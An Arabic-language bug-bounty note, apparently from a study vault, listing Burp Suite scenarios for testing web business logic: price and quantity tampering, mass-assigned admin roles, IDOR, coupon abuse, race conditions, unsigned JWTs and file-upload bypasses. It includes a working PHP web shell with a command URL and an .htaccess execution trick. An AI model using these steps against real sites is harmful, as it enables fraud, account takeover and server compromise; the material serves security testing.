> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[05-business-logic-and-workflows/README|🧠 منطق الأعمال]] / [[05-business-logic-and-workflows/reference/README|📁 reference]]

---

## السيناريوهات العملية الكاملة لكل حالة (دليل Burp Suite العملي)

سأعطيك **كل سيناريو ممكن** لكل وظيفة مع **الخطوات العملية** في Burp Suite. هذا هو الكنز الحقيقي الذي ستستخدمه في الصيد.

---

### أولاً: **حالة السعر (Price Manipulation)**

هذه أكثر ثغرة مالية شيوعاً. المطورون يثقون أحياناً أن السعر القادم من الواجهة هو الصحيح.

#### السيناريو 1: تغيير السعر مباشرة في الطلب

**الطلب الأصلي:**
```http
POST /api/cart/add HTTP/1.1
Host: shop.com

{
  "product_id": 123,
  "quantity": 1,
  "price": 99.99
}
```

**في Burp Suite:**
1. اعترض الطلب بعد الضغط على "أضف إلى السلة"
2. غيّر `price: 99.99` إلى `price: 0.01` أو `price: 0`
3. أرسل الطلب
4. اذهب للسلة - هل السعر 0.01؟

#### السيناريو 2: تغيير السعر في طلب تأكيد الشراء

**الطلب الأصلي:**
```http
POST /api/checkout/confirm HTTP/1.1

{
  "items": [
    {"id": 1, "name": "Laptop", "price": 999.99}
  ],
  "total": 999.99
}
```

**في Burp Suite:**
1. اعترض طلب تأكيد الشراء
2. غيّر `"total": 999.99` إلى `"total": 0.01`
3. أرسل الطلب
4. هل تمت المعاملة بمبلغ 0.01؟

#### السيناريو 3: إضافة حقل خصم غير موجود

**الطلب الأصلي:**
```http
POST /api/checkout HTTP/1.1

{
  "items": [{"id": 1, "price": 100}]
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف حقلاً جديداً:
```json
{
  "items": [{"id": 1, "price": 100}],
  "discount": 100,
  "coupon": "FREEEVERYTHING"
}
```
3. أرسل الطلب
4. هل طبق الخصم؟

#### السيناريو 4: تغيير العملة

**الطلب الأصلي:**
```http
POST /api/pay HTTP/1.1

{
  "amount": 100,
  "currency": "USD"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `"currency": "USD"` إلى `"currency": "EUR"` أو `"currency": "BTC"`
3. أرسل الطلب
4. هل تغير السعر؟ (100 USD = 92 EUR مثلاً)

#### السيناريو 5: قيمة سالبة (Negative Value)

**الطلب الأصلي:**
```http
POST /api/cart/update HTTP/1.1

{
  "product_id": 123,
  "quantity": 2
}
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `"quantity": 2` إلى `"quantity": -1`
3. أرسل الطلب
4. هل أصبح رصيدك يزيد؟ (قد يعني أنك تستلم مالاً بدل الدفع)

#### السيناريو 6: رقم ضخم (Integer Overflow)

**الطلب الأصلي:**
```http
POST /api/cart/add HTTP/1.1

{
  "product_id": 123,
  "quantity": 1
}
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `"quantity": 1` إلى `"quantity": 9999999999`
3. أرسل الطلب
4. هل قبل النظام؟ قد يسبب خطأ أو يتجاوز المخزون

#### السيناريو 7: إعادة طلب الدفع (Race Condition)

**في Burp Suite:**
1. أضف منتجاً إلى السلة
2. اذهب لصفحة الدفع
3. اعترض طلب "تأكيد الدفع"
4. أرسل الطلب إلى **Turbo Intruder**
5. استخدم سكربت متوازي لإرسال 20 طلباً في نفس الوقت
6. هل تم خصم المبلغ مرة واحدة أم 20 مرة؟

#### السيناريو 8: كوبون خصم متعدد الاستخدام

**في Burp Suite:**
1. احصل على كوبون خصم (مثل "WELCOME20")
2. أضف منتجاً للسلة
3. اعترض طلب تطبيق الكوبون
4. أرسل الطلب إلى Repeater
5. أعد إرسال نفس الطلب 10 مرات
6. هل طبق الخصم 10 مرات على نفس الطلب؟

---

### ثانياً: **حالة الفلاتر (Filter Bypass)**

#### السيناريو 1: إزالة الفلتر بالكامل

**الطلب الأصلي:**
```http
GET /api/products?category=electronics&inStock=true
```

**في Burp Suite:**
1. اعترض الطلب
2. احذف كل الباراميترات:
```http
GET /api/products
```
3. أرسل الطلب
4. هل ترى كل المنتجات (حتى غير المتوفرة)؟

#### السيناريو 2: تغيير حالة الفلتر

**الطلب الأصلي:**
```http
GET /api/users?status=active
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `status=active` إلى:
   - `status=all`
   - `status=*`
   - `status=banned`
   - `status=deleted`
   - `status=pending`
3. أرسل الطلب
4. هل ترى حسابات محظورة أو محذوفة؟

#### السيناريو 3: إضافة باراميترات فلتر جديدة

**الطلب الأصلي:**
```http
GET /api/orders
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف باراميترات جديدة:
```http
GET /api/orders?includeAll=true
GET /api/orders?showInternal=true
GET /api/orders?adminView=1
GET /api/orders?debug=true
```
3. أرسل كل محاولة
4. هل تغيرت النتائج؟

#### السيناريو 4: استخدام أحرف Wildcard

**الطلب الأصلي:**
```http
GET /api/search?q=laptop
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `q=laptop` إلى:
   - `q=*`
   - `q=%`
   - `q=_`
   - `q=.*`
3. أرسل الطلب
4. هل ترى كل شيء في قاعدة البيانات؟

#### السيناريو 5: تغيير نوع الفلتر

**الطلب الأصلي:**
```http
GET /api/products?category=electronics
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `category` إلى `category[ne]=electronics` (Not Equal)
3. أو استخدم:
   - `category[gt]=electronics`
   - `category[like]=%`
   - `category[in][]=electronics`
4. أرسل الطلب
5. هل يعيد النظام نتائج مختلفة؟

#### السيناريو 6: تجاوز حد الصفحات

**الطلب الأصلي:**
```http
GET /api/users?page=1&limit=10
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `limit=10` إلى `limit=10000`
3. غيّر `page=1` إلى `page=999`
4. غيّر `page=1` إلى `page=-1`
5. أرسل الطلبات
6. هل يمكنك رؤية صفحات محظورة أو كل البيانات دفعة واحدة؟

#### السيناريو 7: تغيير ترتيب الفرز

**الطلب الأصلي:**
```http
GET /api/users?sort=name&order=asc
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `sort=name` إلى:
   - `sort=password`
   - `sort=email`
   - `sort=created_at`
   - `sort=internal_id`
   - `sort=role`
3. غيّر `order=asc` إلى `order=desc`
4. أرسل الطلب
5. هل يرتب البيانات بحقول حساسة؟

---

### ثالثاً: **حالة التسجيل (Registration)**

#### السيناريو 1: إضافة دور مسؤول

**الطلب الأصلي:**
```http
POST /api/register HTTP/1.1

{
  "username": "hacker",
  "email": "hacker@evil.com",
  "password": "Pass123"
}
```

**في Burp Suite:**
1. اعترض طلب التسجيل
2. أضف حقولاً في نهاية JSON:
```json
{
  "username": "hacker",
  "email": "hacker@evil.com",
  "password": "Pass123",
  "role": "admin",
  "isAdmin": true,
  "user_type": "administrator",
  "permissions": ["*"]
}
```
3. أرسل الطلب
4. سجل دخولك - هل أنت مسؤول؟

#### السيناريو 2: تخطي التحقق من البريد

**الطلب الأصلي:**
```http
POST /api/register HTTP/1.1

{
  "username": "hacker",
  "email": "hacker@evil.com",
  "password": "Pass123"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف:
```json
{
  "username": "hacker",
  "email": "hacker@evil.com",
  "password": "Pass123",
  "email_verified": true,
  "isVerified": true,
  "verified": 1
}
```
3. أرسل الطلب
4. هل تخطيت رسالة "تحقق من بريدك"؟

#### السيناريو 3: التسجيل ببريد موجود

**الطلب الأصلي:**
```http
POST /api/register HTTP/1.1

{
  "email": "existing@email.com",
  "password": "Pass123"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله كما هو
3. هل تم إنشاء حساب ثانٍ بنفس البريد؟
4. أو هل حدث خطأ يكشف معلومات؟

#### السيناريو 4: إضافة حقول رصيد

**الطلب الأصلي:**
```http
POST /api/register HTTP/1.1

{
  "username": "hacker",
  "email": "hacker@evil.com"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف:
```json
{
  "username": "hacker",
  "email": "hacker@evil.com",
  "balance": 1000000,
  "credits": 9999,
  "points": 5000
}
```
3. أرسل الطلب
4. هل رصيدك الجديد مليون دولار؟

#### السيناريو 5: تجاوز كلمة المرور الضعيفة

**الطلب الأصلي:**
```http
POST /api/register HTTP/1.1

{
  "username": "hacker",
  "password": "123"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. جرب كلمات مرور ضعيفة جداً: `"1"`، `"a"`، `""`
3. أرسل الطلب
4. هل قبل النظام كلمة مرور فارغة؟

---

### رابعاً: **حالة تحديث الملف الشخصي (Profile Update)**

#### السيناريو 1: تغيير بريد شخص آخر

**الطلب الأصلي (من حسابك):**
```http
PUT /api/user/update HTTP/1.1
Authorization: Bearer <token_userA>

{
  "email": "newemail@test.com"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف معرف المستخدم:
```json
{
  "user_id": 123,  // معرف الضحية
  "email": "attacker@evil.com"
}
```
3. أرسل الطلب
4. هل تغير بريد الضحية؟

#### السيناريو 2: ترقية نفسك لمسؤول

**الطلب الأصلي:**
```http
PUT /api/user/profile HTTP/1.1

{
  "name": "My New Name",
  "bio": "Hello world"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف:
```json
{
  "name": "My New Name",
  "bio": "Hello world",
  "role": "admin",
  "is_admin": true,
  "permissions": ["manage_users", "delete_posts"]
}
```
3. أرسل الطلب
4. جرب الوصول لوحة تحكم المسؤول

#### السيناريو 3: تغيير حالة الحساب

**الطلب الأصلي:**
```http
PUT /api/user/settings HTTP/1.1

{
  "theme": "dark"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف:
```json
{
  "theme": "dark",
  "account_status": "active",
  "is_banned": false,
  "is_deleted": false,
  "suspended": false
}
```
3. أرسل الطلب
4. هل يمكنك إعادة تفعيل حساب محظور؟

#### السيناريو 4: تغيير كلمة المرور بدون القديمة

**الطلب الأصلي:**
```http
POST /api/user/change-password HTTP/1.1

{
  "old_password": "current123",
  "new_password": "new123"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. احذف `old_password` بالكامل:
```json
{
  "new_password": "hacked123"
}
```
3. أرسل الطلب
4. هل تم تغيير كلمة المرور؟

#### السيناريو 5: رفع صورة شخصية خبيثة

**الطلب الأصلي:**
```http
POST /api/user/avatar HTTP/1.1
Content-Type: multipart/form-data

file=@image.jpg
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر اسم الملف:
   - `file=@shell.php`
   - `file=@malware.exe`
   - `file=@.htaccess`
3. غيّر نوع المحتوى:
   - `Content-Type: application/x-php`
4. أرسل الطلب
5. هل قبل النظام ملف PHP؟

---

### خامساً: **حالة الإعجاب والمتابعة (Social Features)**

#### السيناريو 1: إعجاب مكرر

**الطلب الأصلي:**
```http
POST /api/posts/123/like HTTP/1.1
Authorization: Bearer <token>
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله إلى Repeater
3. أعد إرسال نفس الطلب 50 مرة
4. هل زاد عدد الإعجابات 50 مرة؟

#### السيناريو 2: إعجاب كشخص آخر

**الطلب الأصلي:**
```http
POST /api/like HTTP/1.1

{
  "post_id": 456
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف معرف المستخدم:
```json
{
  "post_id": 456,
  "user_id": 789  // معرف شخص آخر
}
```
3. أرسل الطلب
4. هل يظهر أن الضحية أعجب بالمنشور؟

#### السيناريو 3: متابعة نفس الشخص مرتين

**الطلب الأصلي:**
```http
POST /api/follow/123 HTTP/1.1
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله مرة
3. أرسله مرة ثانية
4. هل زاد عدد المتابعين مرتين؟

#### السيناريو 4: إلغاء متابعة شخص لا تتابعه

**الطلب الأصلي:**
```http
DELETE /api/follow/123 HTTP/1.1
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله وأنت لا تتابع الشخص 123
3. هل يعيد 200 مع رسالة نجاح؟ (هذا خطأ)

#### السيناريو 5: الإبلاغ المكرر

**الطلب الأصلي:**
```http
POST /api/report/post/123 HTTP/1.1

{
  "reason": "spam"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله إلى Intruder
3. أنشئ 100 طلب متوازي
4. هل تم إرسال 100 بلاغ عن نفس المنشور؟
5. هل تم حذف المنشور تلقائياً بسبب كثرة البلاغات؟

---

### سادساً: **حالة الكوبونات والخصومات (Coupons)**

#### السيناريو 1: استخدام الكوبون مراراً

**الطلب الأصلي:**
```http
POST /api/cart/apply-coupon HTTP/1.1

{
  "coupon_code": "WELCOME20"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله إلى Repeater
3. أعد إرساله 10 مرات
4. هل طبق الخصم 10 مرات على نفس الطلب؟

#### السيناريو 2: تخمين أكواد خصم

**في Burp Suite:**
1. أنشئ قائمة بأكواد شائعة:
```
WELCOME20
WELCOME10
FIRSTORDER
DISCOUNT20
SAVE20
SUMMER20
WINTER20
HOLIDAY20
```
2. استخدم Intruder على نقطة تطبيق الكوبون
3. راقب الاستجابات - أي كود يعيد 200؟

#### السيناريو 3: تغيير قيمة الخصم

**الطلب الأصلي:**
```http
POST /api/cart/apply-coupon HTTP/1.1

{
  "coupon_code": "SAVE20",
  "discount_percent": 20
}
```

**في Burp Suite:**
1. اعترض الطلب
2. غيّر `"discount_percent": 20` إلى `"discount_percent": 100`
3. أرسل الطلب
4. هل أصبح المنتج مجانياً؟

#### السيناريو 4: استخدام كوبون منتهي الصلاحية

**الطلب الأصلي:**
```http
POST /api/cart/apply-coupon HTTP/1.1

{
  "coupon_code": "EXPIRED2020"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أرسله
3. هل قبل النظام الكوبون رغم انتهائه؟

#### السيناريو 5: إنشاء كوبون خاص بك

**الطلب الأصلي:**
```http
POST /api/coupon/create HTTP/1.1
Authorization: Bearer <token_user>  // مستخدم عادي

{
  "name": "My Coupon"
}
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف حقولاً:
```json
{
  "name": "My Coupon",
  "discount": 100,
  "unlimited_uses": true,
  "valid_forever": true,
  "applicable_to_all": true
}
```
3. أرسل الطلب
4. هل أنشأت كوبوناً خاصاً بك؟

---

### سابعاً: **حالة الجلسات والتوكنات (Sessions)**

#### السيناريو 1: استخدام توكن بعد تسجيل الخروج

**في Burp Suite:**
1. سجل دخولك وانسخ التوكن
2. سجل خروجك
3. في Repeater، أرسل طلباً بالتوكن القديم
4. هل لا يزال يعمل؟

#### السيناريو 2: توكن لا ينتهي

**الطلب الأصلي:**
```http
POST /api/login HTTP/1.1

{
  "username": "user",
  "password": "pass"
}
```

**الاستجابة:**
```json
{
  "token": "abc123...",
  "expires_in": 3600
}
```

**في Burp Suite:**
1. سجل الدخول
2. غيّر وقت جهازك إلى بعد شهر
3. استخدم نفس التوكن
4. هل لا يزال صالحاً؟

#### السيناريو 3: تعدد الجلسات

**في Burp Suite:**
1. سجل دخولك في متصفح (جلسة 1)
2. سجل دخولك في متصفح آخر (جلسة 2)
3. في الجلسة 1، غيّر كلمة المرور
4. في الجلسة 2، حاول استخدام التوكن القديم
5. هل لا يزال يعمل؟ (يجب ألا يعمل)

#### السيناريو 4: تخمين التوكنات

**في Burp Suite:**
1. حلل نمط التوكنات (JWT غالباً)
2. اذهب إلى [jwt.io](https://jwt.io)
3. فك تشفير التوكن
4. هل يحتوي على `user_id` يمكن تغييره؟
5. غيّر الـ `user_id` وأعد ترميزه
6. استخدم التوكن المعدل

#### السيناريو 5: توكن بلا توقيع

**الطلب الأصلي:**
```http
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

**في Burp Suite:**
1. اذهب إلى [jwt.io](https://jwt.io)
2. الصق التوكن
3. غيّر خوارزمية التوقيع إلى `none`
4. احذف جزء التوقيع
5. استخدم التوكن المعدل في الطلب
6. هل قبله الخادم؟

---

### ثامناً: **حالة رفع الملفات (File Upload)**

#### السيناريو 1: رفع ملف PHP

**الطلب الأصلي:**
```http
POST /api/upload HTTP/1.1
Content-Type: multipart/form-data

file=@image.jpg
```

**في Burp Suite:**
1. أنشئ ملف `shell.php` بالمحتوى:
```php
<?php system($_GET['cmd']); ?>
```
2. اعترض الطلب
3. غيّر اسم الملف:
```
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg
```
4. أرسل الطلب
5. جرب الوصول للملف: `https://target.com/uploads/shell.php?cmd=id`

#### السيناريو 2: تجاوز حد الحجم

**الطلب الأصلي:**
```http
POST /api/upload HTTP/1.1

file=@small.jpg
```

**في Burp Suite:**
1. أنشئ ملفاً ضخماً (1GB) أو استخدم أداة لإنشاء بيانات عشوائية
2. اعترض الطلب
3. استبدل محتوى الملف ببيانات ضخمة
4. أرسل الطلب
5. هل تجمد الخادم أو تعطل؟

#### السيناريو 3: رفع ملف .htaccess

**الطلب الأصلي:**
```http
POST /api/upload HTTP/1.1
```

**في Burp Suite:**
1. أنشئ ملف `.htaccess` بالمحتوى:
```
AddType application/x-httpd-php .jpg
```
2. ارفعه كـ `.htaccess`
3. الآن ارفع `shell.jpg` الذي يحتوي على كود PHP
4. الخادم سيعامل `shell.jpg` كملف PHP!

#### السيناريو 4: تجاوز فحص المحتوى

**الطلب الأصلي:**
```http
POST /api/upload HTTP/1.1

file=@image.jpg
```

**في Burp Suite:**
1. أنشئ ملفاً حقيقياً `real.jpg`
2. أضف كود PHP في نهاية الملف (بعد بيانات الصورة)
3. ارفع الملف
4. هل تم رفضه أم قبوله؟

#### السيناريو 5: رفع ملف لشخص آخر

**الطلب الأصلي:**
```http
POST /api/user/avatar HTTP/1.1
Authorization: Bearer <token_userA>

file=@image.jpg
```

**في Burp Suite:**
1. اعترض الطلب
2. أضف معرف الضحية:
```
POST /api/user/avatar?user_id=123
```
3. أرسل الطلب
4. هل تغيرت صورة الضحية؟

---

### تاسعاً: **حالة العمليات متعددة الخطوات (Multi-step)**

#### السيناريو 1: تخطي خطوة الدفع

**عملية الشراء الطبيعية:**
```
الخطوة 1: POST /cart/add
الخطوة 2: POST /checkout/address
الخطوة 3: POST /checkout/payment
الخطوة 4: POST /order/confirm
```

**في Burp Suite:**
1. أكمل حتى الخطوة 2
2. اعترض طلب الخطوة 3
3. احذفه وأرسل طلب الخطوة 4 مباشرة
4. هل تم تأكيد الطلب بدون دفع؟

#### السيناريو 2: إعادة خطوة بعد إتمامها

**في Burp Suite:**
1. أكمل عملية التسجيل حتى النهاية
2. اعترض طلب الخطوة 2 (مثلاً إدخال البيانات الشخصية)
3. أعد إرساله بعد اكتمال التسجيل
4. هل تم تحديث البيانات مرة أخرى؟

#### السيناريو 3: الترتيب العكسي

**في Burp Suite:**
1. ابدأ من الخطوة الأخيرة أولاً
2. أرسل `POST /order/confirm` بدون الخطوات السابقة
3. هل تم تأكيد طلب فارغ؟

#### السيناريو 4: تغيير بيانات خطوة سابقة

**في Burp Suite:**
1. أكمل حتى الخطوة 3 (الدفع)
2. عدّل طلب الخطوة 2 (العنوان) بعدها
3. أرسل الطلب المعدّل
4. هل تغير العنوان في الطلب المؤكد؟

---

### عاشراً: **حالة الأخطاء والرسائل (Error Messages)**

#### السيناريو 1: التمييز بين 404 و 403

**في Burp Suite:**
1. جرب `/api/users/999999` (رقم غير موجود)
2. سجل النتيجة (404 مثلاً)
3. جرب `/api/users/123` (رقم موجود لكن لا تملك صلاحية)
4. سجل النتيجة (403 مثلاً)
5. الفرق بين الرمزين يكشف وجود المستخدم!

#### السيناريو 2: إجبار الخطأ

**الطلب الأصلي:**
```http
GET /api/users/abc  // إرسال نص بدل رقم
```

**في Burp Suite:**
1. أرسل قيماً غير متوقعة:
   - نص بدل رقم
   - رقم بدل نص
   - JSON غير مكتمل
   - أحرف خاصة
2. هل تظهر رسالة خطأ تحتوي على:
   - مسار الملفات؟
   - استعلام SQL؟
   - أسماء جداول؟

#### السيناريو 3: Debug Mode

**الطلب الأصلي:**
```http
GET /api/users/123
```

**في Burp Suite:**
1. أضف باراميترات تصحيح:
   - `?debug=true`
   - `?debug=1`
   - `?XDEBUG_SESSION_START=1`
   - `?trace=true`
2. هل تظهر معلومات تصحيح حساسة؟

---

### **كيف تستخدم هذا الدليل في الصيد الحقيقي**

1. **اختر وظيفة من التطبيق** (مثل صفحة الدفع)
2. **افتح Burp Suite** وشغّل Intercept
3. **نفذ العملية الطبيعية** (أضف للسلة، ادفع)
4. **طبق كل سيناريو من السيناريوهات أعلاه** على كل طلب
5. **سجل النتائج** في دفترك
6. **كرر** على كل وظيفة في التطبيق

هذا الدليل سيغطي 90% من ثغرات منطق الأعمال التي يمكنك اكتشافها. كل سيناريو هنا تم استخراجه من تقارير حقيقية ناجحة. بالتوفيق في الصيد!